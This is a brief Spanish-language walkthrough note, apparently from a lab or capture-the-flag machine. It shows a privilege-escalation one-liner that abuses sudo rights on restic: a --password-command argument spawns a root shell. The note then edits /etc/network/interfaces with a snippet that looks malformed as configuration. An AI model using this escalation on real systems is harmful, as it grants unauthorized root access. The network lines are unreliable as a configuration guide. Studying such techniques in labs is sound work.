```
sudo -l
cd usr/bin
ls -lat restic
sudo /usr/bin/restic backup -r rest --password-command='/bin/sh -p -c "/bin/sh -p 0<&2 1>&2"'
```

Aqui ya somos root y modificamos las interfaces

```
nano /etc/network/interfaces
```

```
auto enp0s3
auto enp0s3 dhcp
```

